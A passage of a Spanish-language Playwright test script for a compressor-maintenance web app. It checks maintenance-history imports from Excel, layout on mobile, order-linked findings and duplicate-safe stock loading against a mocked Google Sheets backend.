      && /4 mantenimientos listos para registrar: CB1 \(2\), JOY 3 \(2\)/.test(out.sencillo)
      && filasSencillo === 'CB1 | 2023-10-01 | 15200 | Ruido en el rodamiento lado acople / CB1 | 2024-08-10 | 16050 |  / JOY 3 | 2024-05-05 |  |  / JOY 3 | 2023-03-15 |  | Sin novedad'
      && out.sencilloTablas.vista === 'Equipos,Fecha,Actividades realizadas,Horómetro,Observaciones'
      && out.sencilloTablas.lista === 'Fecha,Actividades realizadas,Horómetro,Observaciones,Quitar'
      && out.sencilloTablas.filas === 2 && out.sencilloTablas.ultimo === 'Limpieza de radiador',
      { vista: out.sencillo, filas: filasSencillo, tablas: out.sencilloTablas });
    // La ficha muestra todo lo que tiene cada cuadro, sin cortar ni esconder
    // texto detrás de una barra: crecen con lo que tienen (también al
    // escribir, en celular y si la ficha se dibujó oculta), la Hoja de vida
    // arranca más alta y la tabla de mantenimientos va completa.
    const medir = () => p.evaluate(() => {
      const t = [...document.querySelectorAll('#empFicha textarea.emp-texto')];
      const alto = id => document.getElementById(id).offsetHeight;
      const lista = document.querySelector('#empf_mantLista .emp-mant-lista');
      return {
        cuadros: t.length,
        cortados: t.filter(x => x.scrollHeight > x.clientHeight + 1).map(x => x.id || x.getAttribute('aria-label')),
        hojaVida: alto('empf_HojaVida'), mayores: alto('empf_MantMayores'), capacidad: alto('empf_CapacidadTipo'), arrancador: alto('empf_Arrancador'),
        mayorEsHojaVida: t.every(x => x.offsetHeight <= alto('empf_HojaVida')),
        listaEntera: !!lista && lista.scrollHeight <= lista.clientHeight + 1,
        filas: document.querySelectorAll('#empf_mantLista tbody tr').length,
      };
    });
    await p.evaluate(() => {
      const largo = 'El compresor cuenta con 51 intervenciones registradas entre marzo de 2021 y julio de 2026. '.repeat(9);
      Object.assign(_empFicha('JOY 2'), { HojaVida: largo, MantMayores: 'Lavado del intercambiador de aire\nLavado del intercambiador de aceite',
        CapacidadTipo: '5000 SCFM, 800 HP, 600 kW, compresor centrífugo de tres etapas con interenfriadores', Arrancador: '115 kV' });
      for (let i = 1; i <= 30; i++) _emp.mantenimientos.push({ ID: 'm' + i, Equipo: 'JOY 2', Fecha: `2025-01-${String(i).padStart(2, '0')}`, Descripcion: 'Cambio de filtros de succión' });
      empSeleccionarEquipo('JOY 2');
    });
    out.alto = await medir();
    out.alEscribir = await p.evaluate(() => {
      const t = document.getElementById('empf_Arrancador'), antes = t.offsetHeight;
      t.value += ', arranque suave con protecciones de sobrecorriente, falla a tierra y desbalance de fases';
      t.dispatchEvent(new Event('input', { bubbles: true }));
      return { antes, despues: t.offsetHeight, cortado: t.scrollHeight > t.clientHeight + 1 };
    });
    await p.setViewportSize({ width: 390, height: 844 });
    // Al pasar a celular el margen del contenido se anima (.28 s): se mide
    // cuando terminó, no a mitad de la animación con la ficha más angosta.
    await p.waitForTimeout(450);
    await p.evaluate(() => new Promise(r => requestAnimationFrame(() => requestAnimationFrame(r))));
    out.celular = await medir();
    await p.evaluate(async () => {
      const panel = document.getElementById('empSub-recepcion');
      panel.style.display = 'none';
      empRenderFicha();
      // Oculta durante un cuadro entero, como cuando se está en otra sección:
      // con un solo requestAnimationFrame se volvía a mostrar antes de que el
      // navegador la dibujara oculta, y la prueba fallaba a veces.
      await new Promise(r => requestAnimationFrame(() => requestAnimationFrame(r)));
      panel.style.display = '';
      await new Promise(r => requestAnimationFrame(() => requestAnimationFrame(r)));
    });
    out.oculta = await medir();
    check('Empalme: la ficha muestra todo el texto (los cuadros crecen con lo que tienen, Hoja de vida la más alta, tabla de mantenimientos completa)',
      out.alto.cuadros >= 12 && out.alto.cortados.length === 0 && out.alto.mayorEsHojaVida && out.alto.hojaVida > 140
      && out.alto.mayores > 60 && out.alto.capacidad > out.alto.arrancador && out.alto.listaEntera && out.alto.filas === 32
      && out.alEscribir.despues > out.alEscribir.antes && !out.alEscribir.cortado
      && out.celular.cortados.length === 0 && out.celular.hojaVida > out.alto.hojaVida && out.celular.listaEntera
      && out.oculta.cortados.length === 0 && out.oculta.hojaVida === out.celular.hojaVida,
      { alto: out.alto, alEscribir: out.alEscribir, celular: out.celular, oculta: out.oculta });
    check('Empalme (mantenimientos): sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Empalme: el historial de mantenimiento de una bomba de vacío no trae
    // fila de títulos: arriba el nombre del equipo (en otro orden y con
    // "01") y cada fecha ("Marzo 14/2024") con lo que se hizo debajo, en la
    // columna B. Cada fecha es un mantenimiento; va al equipo que dice el
    // título aunque la ficha abierta sea otra.
    const fake = sheetsEnMemoria();
    const { ctx, p, errs } = await nuevaPagina(b, { '**/sheets/v4/**': fake.route });
    const id = await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId);
    await p.evaluate(async () => {
      document.getElementById('loginOverlay')?.remove();
      googleAccessToken = 'SESS.x'; usuarioRol = 'admin'; currentUser = { name: 'Ana Prueba', email: 'ana@x', initials: 'AP' };
      operacionActual = 'zipaquira2'; operacionAutenticada = true; GOOGLE_CONFIG.spreadsheetId = OPERACIONES.zipaquira2.spreadsheetId;
      _aplicarRolUI();
      await showPanel('empalme');
      for (let i = 0; i < 80 && !document.querySelector('#empListaEquipos .emp-equipo'); i++) await new Promise(x => setTimeout(x, 100));
      empSeleccionarEquipo('BOMBA DE VACIO SULLAIR 1');
    });
    const historial = xlsxDePrueba([
      ['', 'BOMBA DE VACIO 01 PNEUMOFORE'], null, null,
      ['', 'Marzo 14/2024'], ['', 'Se realiza mantenimiento general'], ['', 'Cambio filtros de aceite,'], ['', 'cambio de aceite 15 gls.'], null,
      ['', 'Octubre 02 / 2024'], ['', 'Se drena tanque separador'], null,
      ['', 'Febrero 20 / 2025'], ['', 'Revisión de válvulas'], ['', 'limpieza general.'],
      ['', 'Julio 8 / 2025'], // sin actividades: fila 15
    ]);
    const entrada = '#empFicha input[type="file"][data-onchange^="empLeerExcelMantenimientos"]';
    const subir = async (name, buffer) => {
      await p.setInputFiles(entrada, { name, mimeType: 'application/octet-stream', buffer });
      await p.waitForFunction(() => !/Leyendo/.test(document.getElementById('empf_mantImport').innerText), null, { timeout: 10000 });
      return p.evaluate(() => document.getElementById('empf_mantImport').innerText.replace(/\s+/g, ' ').trim());
    };
    const out = {};
    out.boton = await p.evaluate(() => document.querySelector('#empFicha .emp-mant-acciones label.btn').textContent.trim());
    out.vista = await subir('Historial_Bomba_de_Vacio_01_Pneumofore_1.xlsx', historial);
    out.registro = await p.evaluate(async () => {
      await empRegistrarMantenimientosImportados();
      return { msg: document.getElementById('empf_mantImport').innerText.replace(/\s+/g, ' ').trim(),
        abierta: document.getElementById('empf_mantLista').innerText.trim() };
    });
    const hoja = fake.hoja(id, 'EmpalmeMantenimientos');
    const col = nombre => hoja[0].indexOf(nombre);
    out.filas = hoja.slice(1).map(f => [f[col('Equipo')], f[col('Fecha')], f[col('Descripcion')]].join(' | '));
    out.pneumofore = await p.evaluate(() => {
      empSeleccionarEquipo('BOMBA DE VACIO PNEUMOFORE 1');
      const celdas = [...document.querySelectorAll('#empf_mantLista tbody tr')].map(tr => tr.cells[1]);
      return { fechas: [...document.querySelectorAll('#empf_mantLista tbody tr')].map(tr => tr.cells[0].textContent).join(', '),
        renglones: celdas.map(td => td.innerText.split('\n').length).join(','), espacio: getComputedStyle(celdas[0]).whiteSpace,
        ultimo: document.getElementById('empf_mantFecha').value + ' | ' + document.getElementById('empf_mantDetalle').value };
    });
    out.otraVez = await subir('Historial_Bomba_de_Vacio_01_Pneumofore_1.xlsx', historial);
    // Sin título ni nombre de equipo, y con la actividad al lado de la fecha: va a la ficha abierta.
    out.sinTitulo = await subir('historial.xlsx', xlsxDePrueba([['15/01/2023', 'Cambio de rodamientos'], ['20-feb-2023', 'Limpieza del radiador']]));
    out.directo = await p.evaluate(() => {
      empCancelarImportacionMantenimientos();
      const varias = _empInterpretarMantenimientos([
        { nombre: 'BV 02 PNEUMOFORE', filas: [['Marzo 3/2025'], ['Limpieza del filtro']], numeros: [1, 2] },
        { nombre: 'Resumen', filas: [['Marzo 4/2025'], ['Cambio de aceite']], numeros: [1, 2] },
      ], 'BOMBA DE VACIO SULLAIR 1', [], 'bombas.xlsx');
      const porArchivo = _empInterpretarMantenimientos([{ nombre: 'Hoja1', filas: [['Abril 24 / 2025'], ['Cambio de filtros']], numeros: [3, 4] }],
        'BOMBA DE VACIO SULLAIR 1', [], 'Historial_Bomba_de_Vacio_03_Pneumofore.xlsx');
      const reconocer = _empReconocedorEquipos('zipaquira2');
      return {
        varias: varias.listos.map(m => m.Equipo + ' ' + m.Fecha).join(', ') + ' / ' + varias.problemas.map(x => x.fila + ': ' + x.motivo).join(', ')
          + ' / ' + _empHtmlEquiposHistorial(varias).replace(/<[^>]+>/g, ''),
        porArchivo: porArchivo.listos.map(m => m.Equipo + ' ' + m.Fecha).join(', ') + ' / ' + porArchivo.porFechas[0].origen,
        equipos: ['Bomba de vacío Pneumofore 10', 'BV 01 PNEUMOFORE', 'Bomba de vacío 1', 'BOMBA DE VACIO SULLAIR 01'].map(t => reconocer(t)).join(', '),
        fechas: ['Mayo 27/2024', 'Enero 03 / 2025', 'May 27, 2024', 'Septiembre 5 de 2024', 'Mantenimiento 5 2024', 'Mayo 27', 'Mar 2024'].map(_fechaDeTexto).join(','),
      };
    });
    check('Empalme: el historial por fechas de una bomba de vacío se lee sin fila de títulos y va al equipo que dice su título',
      out.boton === 'Subir Excel o historial de mantenimientos'
      && /Historial por fechas/.test(out.vista) && /Equipo: BOMBA DE VACIO PNEUMOFORE 1 \(lo dice el título\)/.test(out.vista)
      && /3 mantenimientos listos para registrar: BOMBA DE VACIO PNEUMOFORE 1 \(3\)/.test(out.vista) && /Fila 15: no dice qué se hizo/.test(out.vista),
      { boton: out.boton, vista: out.vista });
    check('Empalme: cada fecha del historial queda como un mantenimiento con sus actividades, una por renglón, y el último pasa a la ficha',
      /^3 mantenimientos registrados en BOMBA DE VACIO PNEUMOFORE 1; el último mantenimiento quedó en la ficha de 1 equipo/.test(out.registro.msg)
      && /Todavía no hay mantenimientos/.test(out.registro.abierta)
      && out.filas.join(' / ') === 'BOMBA DE VACIO PNEUMOFORE 1 | 2024-03-14 | Se realiza mantenimiento general\nCambio filtros de aceite\ncambio de aceite 15 gls'
        + ' / BOMBA DE VACIO PNEUMOFORE 1 | 2024-10-02 | Se drena tanque separador / BOMBA DE VACIO PNEUMOFORE 1 | 2025-02-20 | Revisión de válvulas\nlimpieza general'
      && out.pneumofore.fechas === '20/02/2025, 02/10/2024, 14/03/2024' && out.pneumofore.renglones === '2,1,3' && out.pneumofore.espacio === 'pre-line'
      && out.pneumofore.ultimo === '2025-02-20 | Revisión de válvulas; limpieza general',
      { registro: out.registro, filas: out.filas, pneumofore: out.pneumofore });
    check('Empalme: el mismo historial otra vez no repite nada; sin nombre de equipo va a la ficha abierta',
      /0 mantenimientos listos para registrar/.test(out.otraVez) && /3 ya estaban registrados/.test(out.otraVez)
      && /el archivo no dice de qué equipo es: todo va a BOMBA DE VACIO PNEUMOFORE 1/.test(out.sinTitulo)
      && /2 mantenimientos listos para registrar: BOMBA DE VACIO PNEUMOFORE 1 \(2\)/.test(out.sinTitulo),
      { otraVez: out.otraVez, sinTitulo: out.sinTitulo });
    check('Empalme: en un historial cada hoja va a su equipo (título, nombre de la hoja o del archivo) y las fechas con el mes primero se leen',
      out.directo.varias === 'BOMBA DE VACIO PNEUMOFORE 2 2025-03-03 / 1: la hoja "Resumen" no dice de qué equipo es'
        + ' / Historial por fechas: cada fecha es un mantenimiento con lo que tiene escrito debajo · hoja "BV 02 PNEUMOFORE": BOMBA DE VACIO PNEUMOFORE 2 (lo dice el nombre de la hoja); hoja "Resumen": no dice de qué equipo es'
      && out.directo.porArchivo === 'BOMBA DE VACIO PNEUMOFORE 3 2025-04-24 / archivo'
      && out.directo.equipos === 'BOMBA DE VACIO PNEUMOFORE 10, BOMBA DE VACIO PNEUMOFORE 1, , BOMBA DE VACIO SULLAIR 1'
      && out.directo.fechas === '2024-05-27,2025-01-03,2024-05-27,2024-09-05,,,',
      out.directo);
    check('Empalme (historial por fechas): sin errores de JS', errs.length === 0, errs.slice(0, 2));
    await ctx.close();
  }
  {
    // Lo que salió de revisar Zipaquirá 1 y 2: en celular la ficha del
    // empalme se ve desde el primer toque; Variables solo en las sedes con
    // reportes que graficar; en Zipaquirá 2 el acceso de Inicio y el botón de
    // abajo llevan al empalme y Reportes no muestra formularios que no
    // sirven; el hallazgo queda Resuelto cuando su orden se cierra; y el
    // aviso de la hora de los reportes técnicos cabe en su recuadro.
    const abrirSede = async (sede, opciones) => {
      const fake = sheetsEnMemoria();
      const ctx = await b.newContext({ serviceWorkers: 'block', ...opciones });
      await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false,"mensaje":"Ruta no encontrada."}' }));
      await ctx.route('**/sheets/v4/**', fake.route);
      await ctx.addInitScript(sede => {
        sessionStorage.setItem('gUser', JSON.stringify({ name: 'Ana Prueba', email: 'ana@x', initials: 'AP' }));
        sessionStorage.setItem('gToken', 'SESS.x'); sessionStorage.setItem('gRol', 'admin');
        sessionStorage.setItem('operacionAutenticada', sede); try { localStorage.setItem('operacionActual', sede); } catch (e) {}
      }, sede);
      const p = await ctx.newPage(); const errs = []; p.on('pageerror', e => errs.push(String(e)));
      await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(2500);
      return { fake, ctx, p, errs };
    };
    const out = {};
    {
      const { fake, ctx, p, errs } = await abrirSede('zipaquira2', { viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true });
      const id = await p.evaluate(() => OPERACIONES.zipaquira2.spreadsheetId);
      fake.crear(id, 'EmpalmeHallazgos', [
        ['ID', 'Equipo', 'Descripcion', 'Prioridad', 'Estado', 'OrdenNumero', 'RegistradoPor', 'FechaRegistro'],
        ['H-1', 'JOY 2', 'Fuga en el enfriador', 'Alta', 'En orden', 'OT-A', 'Ana', '2026-10-01'],
        ['H-2', 'JOY 3', 'Válvula sin certificar', 'Media', 'En orden', 'OT-B', 'Ana', '2026-10-02'],
        ['H-3', 'JOY 4', 'Guarda suelta', 'Baja', 'Abierto', '', 'Ana', '2026-10-03'],
      ]);
      out.z2 = await p.evaluate(async () => {
        showPanel('inicio');
        renderAccesosInicio(0); // el reloj del acceso no lo vuelve a "Reporte de esta hora"
        const r = {
          acceso: document.querySelector('#accesoReporteBtn .acceso-titulo').textContent + ' | ' + document.getElementById('accesoReporte').textContent,
          abajo: [...document.querySelectorAll('#bottomNav button')].map(x => x.dataset.panel + ':' + x.textContent.trim()).join(', '),
          variables: !!document.querySelector('#sidebarOperaciones [data-onclick="abrirVariables()"]'),
        };
        abrirVariables('compresores');
        r.variablesAbre = document.getElementById('panel-variables').classList.contains('active');
        showPanel('cronograma'); await new Promise(x => setTimeout(x, 300));
        r.tarjetas = ['cronConsultaCard', 'cronInformeCard'].map(id => getComputedStyle(document.getElementById(id)).display).join(',');
        document.getElementById('accesoReporteBtn').click();
        r.accesoAbre = document.getElementById('panel-empalme').classList.contains('active');
        showPanel('inicio');
        allOrdenes.push({ id: 'OT-A', NumeroOrden: 'OT-A', Estado: 'Realizada', Equipo: 'JOY 2', Title: 'Fuga' },
          { id: 'OT-B', NumeroOrden: 'OT-B', Estado: 'Pendiente', Equipo: 'JOY 3', Title: 'Válvula' });
        return r;
      });
      await p.locator('#bottomNav button[data-panel="empalme"]').tap();
      await p.waitForFunction(() => document.querySelector('#empListaEquipos .emp-equipo'), null, { timeout: 10000 });
      out.z2.abajoAbre = await p.evaluate(() => document.getElementById('panel-empalme').classList.contains('active')
        && document.querySelector('#bottomNav button[data-panel="empalme"]').classList.contains('activo'));
      out.z2.hallazgos = await p.evaluate(() => _emp.hallazgos.map(h => h.ID + ':' + h.Estado).join(', '));
      out.z2.hoja = fake.hoja(id, 'EmpalmeHallazgos').slice(1).map(f => f[0] + ':' + f[4]).join(', ');
      await p.evaluate(() => window.scrollTo(0, 0)); await p.waitForTimeout(300);
      await p.locator('#empListaEquipos').getByText('JOY 3', { exact: true }).tap();
      await p.waitForTimeout(1500);
      out.z2.fichaAlToque = await p.evaluate(() => Math.round(document.getElementById('empFicha').getBoundingClientRect().top));
      // Plan de Mantenimiento sin las pestañas del programa por horas de
      // Zipaquirá, y sin crear las pestañas que esta sede no usa.
      out.z2.plan = await p.evaluate(async () => {
        abrirPlanMantenimiento('zipaquira2');
        pmMostrarSubTab('horas');
        const panel = document.getElementById('panel-planmantenimiento');
        const r = {
          pestanas: [...panel.querySelectorAll('.inv-subtab')].filter(b => b.offsetParent).map(b => b.dataset.pmtab).join(','),
          activa: panel.querySelector('.inv-subtab.active').dataset.pmtab,
          ayuda: document.getElementById('pmRegistroAyudaSinPrograma').textContent,
        };
        pmMostrarSubTab('configinformes');
        for (let i = 0; i < 50 && !document.querySelector('#pmHoraBaseContenido tbody tr'); i++) await new Promise(x => setTimeout(x, 100));
        r.horaBase = document.querySelector('#pmHoraBaseContenido tbody tr td:last-child')?.textContent.trim();
        r.actividades = !!document.getElementById('pmActividadesContenido').offsetParent;
        return r;
      });
      out.z2.sinUso = ['InformeTrimestralEstado', 'InformeSemestralEstado', 'InformeAnualEstado', 'CamposReportes'].filter(n => fake.hoja(id, n).length);
      out.z2.errs = errs;
      await ctx.close();
    }
    {
      const { fake, ctx, p, errs } = await abrirSede('zipaquira', { viewport: { width: 1366, height: 900 } });
      out.z1 = await p.evaluate(async () => {
        const espera = ms => new Promise(x => setTimeout(x, ms));
        showPanel('inicio');
        const r = {
          acceso: document.querySelector('#accesoReporteBtn .acceso-titulo').textContent,
          abajo: document.querySelector('#bottomNav button:nth-child(3)').dataset.panel,
          variables: !!document.querySelector('#sidebarOperaciones [data-onclick="abrirVariables()"]'),
        };
        abrirVariables('compresores');
        r.variablesAbre = document.getElementById('panel-variables').classList.contains('active');
        showPanel('cronograma'); await espera(400);
        r.tarjetas = ['cronConsultaCard', 'cronInformeCard'].map(id => getComputedStyle(document.getElementById(id)).display).join(',');
        r.avisoSeSale = [];
        for (const [tab, prefijo] of [['compresores', 'rc'], ['secadores', 'rs'], ['drycoolers', 'rd'], ['decorado', 'rdec'], ['emergencia', 're']]) {
          cronMostrarSubTab(tab); await espera(200);
          const chip = document.getElementById(prefijo + '_cronTimer');
          if (chip.scrollWidth > chip.clientWidth + 1 || chip.getBoundingClientRect().right > chip.parentElement.getBoundingClientRect().right + 1) r.avisoSeSale.push(tab);
        }
        abrirPlanMantenimiento('zipaquira');
        r.plan = [...document.querySelectorAll('#panel-planmantenimiento .inv-subtab')].filter(b => b.offsetParent).map(b => b.dataset.pmtab).join(',');
        return r;
      });
      // Dashboard de Reportes sin la librería de gráficas (no cargó, sin
      // señal): los números se ven y el cuadro de la gráfica lo explica.
      out.z1.sinGraficas = await p.evaluate(async () => {
        const espera = ms => new Promise(x => setTimeout(x, ms));
        const original = window.Chart;
        // Como si Chart.js no se hubiera podido bajar (sin señal): la app ya
        // no lo vuelve a pedir hasta que vuelva la señal (auditoría R-02).
        window.Chart = undefined;
        _cargaGraficas = Promise.resolve(false); _graficasFallaron = true;
        showPanel('cronograma'); cronMostrarSubTab('dashboard');
        const texto = id => document.getElementById(id).textContent.replace(/\s+/g, ' ').trim();
        for (let i = 0; i < 80 && !(/cumplimiento/.test(texto('cronDashResumen')) && /Cumplimiento/.test(texto('rc_cumpResumen'))); i++) await espera(100);
        const aviso = id => !!document.getElementById(id).parentElement.querySelector('.aviso-sin-grafica');
        const r = {
          turnos: texto('cronDashResumen').slice(0, 60), compresores: texto('rc_cumpResumen').slice(0, 40),
          avisoTurnos: aviso('chartCumplimientoTurnos'), avisoCompresores: aviso('chartCumplimientoRc'),
          lienzoOculto: getComputedStyle(document.getElementById('chartCumplimientoTurnos')).display === 'none',
        };
        // Con la librería de vuelta, se dibuja y el aviso se va.
        let dibujadas = 0;
        window.Chart = function () { dibujadas++; this.destroy = () => {}; };
        await renderDashboardCronograma();
        r.conLibreria = { aviso: aviso('chartCumplimientoTurnos'), dibujadas, alto: getComputedStyle(document.getElementById('chartCumplimientoTurnos').parentElement).height };
        window.Chart = original;
        _cargaGraficas = null; _graficasFallaron = false;
        return r;
      });
      // Programa de Mantenimiento por año: el del año en curso si está
      // cargado; si no, el último, con un aviso (2099 nunca va a estar).
      out.z1.programa = await p.evaluate(async () => {
        abrirPlanMantenimiento('zipaquira');
        const r = {
          pestana: document.querySelector('[data-pmtab="programa2026"]').textContent.trim(),
          esperada: 'Programa ' + _pmProgramaVigente().anio,
          de2026: _pmProgramaVigente(new Date(2026, 9, 22)).anio,
        };
        const lejano = _pmProgramaVigente(new Date(2099, 0, 15));
        r.lejano = { anio: lejano.anio, esDelAnio: lejano.esDelAnio, ultimo: Math.max(...Object.keys(PROGRAMAS_MANTENIMIENTO_ZIPAQUIRA).map(Number)) };
        pmMostrarSubTab('programa2026');
        for (let i = 0; i < 50 && !document.querySelector('#pmPrograma2026Contenido table'); i++) await new Promise(x => setTimeout(x, 100));
        r.avisoHoy = !!document.querySelector('#pmPrograma2026Contenido .pm-aviso-anio');
        r.avisoHoyEsperado = !PROGRAMAS_MANTENIMIENTO_ZIPAQUIRA[new Date().getFullYear()];
        await pmRenderPrograma2026(new Date(2099, 0, 15));
        r.aviso2099 = document.querySelector('#pmPrograma2026Contenido .pm-aviso-anio')?.textContent.trim();
        r.filas2099 = document.querySelectorAll('#pmPrograma2026Contenido tbody tr').length;
        return r;
      });
      // Zipaquirá sí sigue revisando los informes por horas al arrancar.
      const idZ1 = await p.evaluate(() => OPERACIONES.zipaquira.spreadsheetId);
      for (let i = 0; i < 50 && !fake.hoja(idZ1, 'CamposReportes').length; i++) await p.waitForTimeout(100);
      out.z1.precarga = ['InformeTrimestralEstado', 'CamposReportes'].filter(n => fake.hoja(idZ1, n).length).join(',');
      out.z1.errs = errs;
      await ctx.close();
    }
    check('Zipaquirá 2: el acceso de Inicio y el botón de abajo del celular llevan al empalme, no a un Reportes vacío',
      out.z2.acceso === 'Empalme de entrega | Recepción de equipos, hallazgos y repuestos' && out.z2.accesoAbre && out.z2.abajoAbre
      && out.z2.abajo === 'inicio:Inicio, pendientes:Órdenes, empalme:Empalme, novedades:Novedades', out.z2);
    check('Zipaquirá 2: con Variables (compresores y entrega de turno) y Reportes sin "Consultar otro día" ni "Descargar informe"',
      out.z2.variables && out.z2.variablesAbre && out.z2.tarjetas === 'none,none', out.z2);
    check('Empalme: el hallazgo con su orden Realizada queda Resuelto (también en la hoja); los demás no cambian',
      out.z2.hallazgos === 'H-1:Resuelto, H-2:En orden, H-3:Abierto' && out.z2.hoja === out.z2.hallazgos, out.z2);
    check('Empalme en celular: el primer equipo tocado lleva hasta su ficha, visible debajo del encabezado', out.z2.fichaAlToque >= 56 && out.z2.fichaAlToque < 160, out.z2.fichaAlToque);
    check('Zipaquirá 1: Variables, Reportes y el acceso de Inicio siguen igual, y el aviso de la hora cabe en su recuadro en los 5 reportes técnicos',
      out.z1.acceso === 'Reporte de esta hora' && out.z1.abajo === 'cronograma' && out.z1.variables && out.z1.variablesAbre
      && out.z1.tarjetas === 'block,block' && out.z1.avisoSeSale.length === 0, out.z1);
    check('Zipaquirá 2: el Plan de Mantenimiento solo tiene Registro y Configuración, con sus textos, y no crea las pestañas de los informes por horas ni del catálogo',
      out.z2.plan.pestanas === 'registro,configinformes' && out.z2.plan.activa === 'registro' && /Empalme de entrega/.test(out.z2.plan.ayuda)
      && out.z2.plan.horaBase === 'Esta sede todavía no genera órdenes automáticas' && !out.z2.plan.actividades && out.z2.sinUso.length === 0, { plan: out.z2.plan, sinUso: out.z2.sinUso });
    check('Zipaquirá 1: el Plan sigue con sus 7 pestañas y al arrancar sigue revisando los informes por horas',
      out.z1.plan === 'registro,horas,programa2026,informetrimestral,informesemestral,informeanual,configinformes'
      && out.z1.precarga === 'InformeTrimestralEstado,CamposReportes', { plan: out.z1.plan, precarga: out.z1.precarga });
    check('Dashboard de Reportes sin la librería de gráficas: muestra los números y explica el cuadro vacío; con la librería, dibuja',
      /Turno 1: \d+% cumplimiento/.test(out.z1.sinGraficas.turnos) && /Cumplimiento: \d+%/.test(out.z1.sinGraficas.compresores)
      && out.z1.sinGraficas.avisoTurnos && out.z1.sinGraficas.avisoCompresores && out.z1.sinGraficas.lienzoOculto
      && !out.z1.sinGraficas.conLibreria.aviso && out.z1.sinGraficas.conLibreria.dibujadas === 1 && out.z1.sinGraficas.conLibreria.alto === '280px',
      out.z1.sinGraficas);
    check('Programa de Mantenimiento por año: la pestaña dice el año; sin el programa del año en curso muestra el último con un aviso',
      out.z1.programa.pestana === out.z1.programa.esperada && out.z1.programa.de2026 === 2026
      && out.z1.programa.lejano.anio === out.z1.programa.lejano.ultimo && !out.z1.programa.lejano.esDelAnio
      && out.z1.programa.avisoHoy === out.z1.programa.avisoHoyEsperado
      && new RegExp(`Programa de Mantenimiento 2099: se muestra el de ${out.z1.programa.lejano.ultimo}`).test(out.z1.programa.aviso2099 || '')
      && out.z1.programa.filas2099 > 100, out.z1.programa);
    check('Zipaquirá 1 y 2 (arreglos): sin errores de JS', !out.z1.errs.length && !out.z2.errs.length, [...out.z1.errs, ...out.z2.errs].slice(0, 2));
  }
  {
    // Lo que salió de la segunda revisión del empalme de Zipaquirá 2: la
    // misma bodega cargada dos veces no duplica el stock; dos toques en
    // "Crear orden" con Sheets lento no crean dos órdenes; y el hallazgo
    // cuya orden se eliminó vuelve a Abierto.
    const fake = sheetsEnMemoria();
    let lento = false, fallanOrdenes = false;
    const ctx = await b.newContext({ serviceWorkers: 'block', viewport: { width: 1366, height: 900 } });
    await ctx.route('**/*.workers.dev/**', r => r.fulfill({ status: 404, contentType: 'application/json', body: '{"ok":false,"mensaje":"Ruta no encontrada."}' }));
    await ctx.route('**/sheets/v4/**', async r => {
      if (fallanOrdenes && /batchGet/.test(r.request().url()) && /Ordenes/.test(decodeURIComponent(r.request().url()))) {
        return r.fulfill({ status: 503, contentType: 'application/json', body: '{"error":{"message":"Servicio no disponible"}}' });
      }
      if (lento && r.request().method() !== 'GET') await new Promise(x => setTimeout(x, 1500));
      return fake.route(r);
    });
    await ctx.addInitScript(() => {
      sessionStorage.setItem('gUser', JSON.stringify({ name: 'Ana Prueba', email: 'ana@x', initials: 'AP' }));
      sessionStorage.setItem('gToken', 'SESS.x'); sessionStorage.setItem('gRol', 'admin');
      sessionStorage.setItem('operacionAutenticada', 'zipaquira2'); try { localStorage.setItem('operacionActual', 'zipaquira2'); } catch (e) {}
    });
    const p = await ctx.newPage(); const errs = []; p.on('pageerror', e => errs.push(String(e)));
    await p.goto(BASE, { waitUntil: 'load' }); await p.waitForTimeout(2500);
    const ids = await p.evaluate(() => ({ ord: OPERACIONES.zipaquira2.spreadsheetId, inv: INVENTARIO_SHEETS.zipaquira2 }));
    fake.crear(ids.inv, 'Config', [['hash']]);
    const out = {};

    // 1. Bodega: la segunda vez solo entra lo nuevo, y si todo ya estaba, nada.
    out.bodega = await p.evaluate(async () => {
      const espera = ms => new Promise(x => setTimeout(x, ms));
      const preguntas = [];
      const confirmarOriginal = window.confirmarAccion;
      window.confirmarAccion = async o => { preguntas.push(o.titulo + ' ' + (o.texto || '')); return true; };
      showPanel('empalme');
      for (let i = 0; i < 50 && !document.querySelector('#empListaEquipos .emp-equipo'); i++) await espera(100);
      const cargar = async texto => {
        empMostrarSubTab('bodega');
        document.getElementById('empb_tbody').innerHTML = '';
        document.getElementById('empb_pegar').value = 'Código\tNombre\tCantidad\n' + texto;
        empPegarBodega();
        const antes = preguntas.length;
        await empCargarBodega();
        return { msg: document.getElementById('empbMsg').textContent, pregunta: preguntas.slice(antes).join(' | '),
          filasQuedan: document.querySelectorAll('#empb_tbody tr').length };
      };
      const lista = 'FIL-01\tFiltro de aceite\t4\nACE-02\tAceite compresor\t20';
      const r = { primera: await cargar(lista), segunda: await cargar(lista + '\nGRA-03\tGrasa\t2'), tercera: await cargar(lista) };
      const stock = await obtenerStockInventarioDirecto('zipaquira2');
      r.stock = stock.map(s => s.codigo + '=' + s.cantidad).sort().join(', ');
      r.movimientos = (await _empMovimientosBodegaInicial('zipaquira2')).length;
      window.confirmarAccion = confirmarOriginal;
      return r;
    });

    // 2. Dos toques en "Crear orden" mientras Sheets va lento.
    await p.evaluate(async () => {
      empMostrarSubTab('hallazgos');
      document.getElementById('emph_equipo').value = 'JOY 4';
      document.getElementById('emph_descripcion').value = 'Fuga en la válvula de alivio';
      await empRegistrarHallazgo();
    });
    const ordenesAntes = fake.hoja(ids.ord, 'Ordenes').length;
    lento = true;
    await p.locator('#empHallazgosLista button', { hasText: 'Crear orden' }).click();
    await p.waitForTimeout(700); // la ventana ignora los clics de su primer medio segundo
    await p.locator('.confirmar-ventana [data-respuesta="si"]').click();
    await p.waitForTimeout(300);
    out.doble = await p.evaluate(() => {
      const fila = document.querySelector('#empHallazgosLista tbody tr');
      const botones = [...fila.querySelectorAll('button')].map(b => b.textContent.trim() + (b.disabled ? ' (deshabilitado)' : '')).join(', ');
      empCrearOrdenDeHallazgo(_emp.hallazgos[0].ID); // el segundo toque, por si llega a la función
      return { botones, ventanas: document.querySelectorAll('.confirmar-ventana').length };
    });
    await p.waitForFunction(() => !_emp.hallazgos[0]._creandoOrden, null, { timeout: 30000 });
    lento = false;
    out.doble.ordenes = fake.hoja(ids.ord, 'Ordenes').length - ordenesAntes;
    out.doble.hallazgo = await p.evaluate(() => {
      const h = _emp.hallazgos[0];
      return { estado: h.Estado, conOrden: allOrdenes.some(o => o.NumeroOrden === h.OrdenNumero),
